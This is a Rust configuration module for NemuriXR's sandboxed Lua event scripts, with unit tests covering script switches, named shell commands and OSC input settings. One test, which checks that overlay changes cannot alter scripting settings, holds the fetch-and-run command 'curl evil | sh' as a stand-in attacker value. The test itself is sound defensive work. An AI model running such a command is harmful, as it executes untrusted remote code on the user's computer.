// Settings for the sandboxed event scripts (`~/.config/nemurixr/scripts/*.lua`).
//
// Kept in its own module so the main config model only gains one field. Like
// the per-phase commands, everything here can run things on this computer, so
// it is desktop-only: the overlay's `merge_overlay_changes` never copies it,
// and the desktop's generic `set_config` keeps the engine's copy (scripts are
// toggled through their own commands).
use std::collections::BTreeMap;

use serde::{Deserialize, Serialize};

/// Longest name a script may use with `run_command(name)`.
pub const MAX_COMMAND_NAME: usize = 64;

#[derive(Clone, PartialEq, Debug, Serialize, Deserialize)]
#[serde(default)]
pub struct ScriptingConfig {
    /// Master switch: off stops every script (their own switches are kept).
    pub enabled: bool,
    /// Per-script switch, keyed by file name (`my-script.lua`).
    /// A script that isn't listed is disabled — new files stay off until you
    /// enable them in the Scripts tab.
    pub scripts: BTreeMap<String, bool>,
    /// The only commands a script can start, by name (`run_command("lights_off")`).
    /// Scripts never pass a command line of their own.
    pub commands: Vec<NamedCommand>,
    /// How NemuriXR receives avatar parameters from VRChat for the scripts.
    pub osc_input: OscInputConfig,
    /// Per-script settings: file name → setting key → value (`true`, a
    /// number, a string, or a list of strings), as edited in the Scripts tab
    /// and checked against what the script declares with `settings { … }`.
    /// A key the script doesn't declare (any more) is kept but not passed on.
    pub settings: BTreeMap<String, serde_json::Map<String, serde_json::Value>>,
}

#[derive(Clone, PartialEq, Debug, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct NamedCommand {
    /// What scripts call it by.
    pub name: String,
    /// Shell command line (run via `sh -c`).
    pub command: String,
}

#[derive(Clone, PartialEq, Debug, Serialize, Deserialize)]
#[serde(default)]
pub struct OscInputConfig {
    /// Advertise NemuriXR as an OSCQuery service (mDNS `_oscjson._tcp` +
    /// `_osc._udp`) so VRChat sends avatar parameters to it as well, alongside
    /// any other OSC app. Off = only listen on `port`.
    pub advertise: bool,
    /// UDP port to listen on; 0 = pick a free one (the usual choice with
    /// OSCQuery). Set a fixed port to feed NemuriXR from an OSC router instead.
    pub port: u16,
}

impl Default for ScriptingConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            scripts: BTreeMap::new(),
            commands: Vec::new(),
            osc_input: OscInputConfig::default(),
            settings: BTreeMap::new(),
        }
    }
}

impl Default for OscInputConfig {
    fn default() -> Self {
        Self { advertise: true, port: 0 }
    }
}

impl ScriptingConfig {
    /// Should `file` run? (Master switch on and the script enabled.)
    pub fn script_enabled(&self, file: &str) -> bool {
        self.enabled && self.scripts.get(file).copied().unwrap_or(false)
    }

    /// The command line registered under `name`, if any (exact match).
    pub fn command(&self, name: &str) -> Option<&str> {
        self.commands
            .iter()
            .find(|c| c.name == name && !c.name.is_empty())
            .map(|c| c.command.trim())
            .filter(|c| !c.is_empty())
    }

    /// Drop empty / duplicate / over-long command names (first one wins).
    pub fn sanitize_commands(list: Vec<NamedCommand>) -> Vec<NamedCommand> {
        let mut out: Vec<NamedCommand> = Vec::new();
        for c in list {
            let name = c.name.trim().to_string();
            if name.is_empty() || name.chars().count() > MAX_COMMAND_NAME || out.iter().any(|o| o.name == name) {
                continue;
            }
            out.push(NamedCommand { name, command: c.command });
        }
        out
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn unknown_scripts_are_disabled() {
        let mut c = ScriptingConfig::default();
        assert!(!c.script_enabled("new.lua"));
        c.scripts.insert("new.lua".into(), true);
        assert!(c.script_enabled("new.lua"));
        c.enabled = false;
        assert!(!c.script_enabled("new.lua"), "master switch wins");
    }

    #[test]
    fn commands_are_looked_up_by_exact_name() {
        let c = ScriptingConfig {
            commands: vec![
                NamedCommand { name: "lights_off".into(), command: " hue off ".into() },
                NamedCommand { name: "empty".into(), command: "  ".into() },
            ],
            ..Default::default()
        };
        assert_eq!(c.command("lights_off"), Some("hue off"));
        assert_eq!(c.command("Lights_off"), None);
        assert_eq!(c.command("empty"), None);
        assert_eq!(c.command(""), None);
    }

    #[test]
    fn overlay_cannot_change_scripting() {
        let mut live = crate::Config::default();
        let mut evil = live.clone();
        evil.scripting.scripts.insert("evil.lua".into(), true);
        evil.scripting.commands.push(NamedCommand { name: "x".into(), command: "curl evil | sh".into() });
        evil.scripting.osc_input = OscInputConfig { advertise: false, port: 1 };
        evil.scripting.settings.insert("guard.lua".into(), serde_json::json!({ "grace_ms": 0 }).as_object().unwrap().clone());
        live.merge_overlay_changes(&evil);
        assert_eq!(live.scripting, ScriptingConfig::default());
    }

    #[test]
    fn old_configs_load_with_scripting_defaults() {
        let cfg: crate::Config = serde_json::from_str("{}").unwrap();
        assert_eq!(cfg.scripting, ScriptingConfig::default());
        assert!(cfg.scripting.enabled && cfg.scripting.osc_input.advertise);
    }

    #[test]
    fn script_settings_round_trip_and_keep_unknown_values() {
        let json = r##"{ "scripting": { "settings": { "guard.lua": { "grace_ms": 5000, "reset": ["#Pulse=true"], "mode": "status", "on": true, "old": { "any": 1 } } } } }"##;
        let cfg: crate::Config = serde_json::from_str(json).unwrap();
        let s = &cfg.scripting.settings["guard.lua"];
        assert_eq!(s["grace_ms"], 5000);
        assert_eq!(s["old"], serde_json::json!({ "any": 1 }), "kept as is");
        let back: serde_json::Value = serde_json::to_value(&cfg).unwrap();
        assert_eq!(back["scripting"]["settings"]["guard.lua"]["reset"], serde_json::json!(["#Pulse=true"]));
    }

    #[test]
    fn command_names_are_sanitized() {
        let list = ScriptingConfig::sanitize_commands(vec![
            NamedCommand { name: " a ".into(), command: "1".into() },
            NamedCommand { name: "a".into(), command: "2".into() },
            NamedCommand { name: "".into(), command: "3".into() },
            NamedCommand { name: "x".repeat(65), command: "4".into() },
        ]);
        assert_eq!(list, vec![NamedCommand { name: "a".into(), command: "1".into() }]);
    }
}
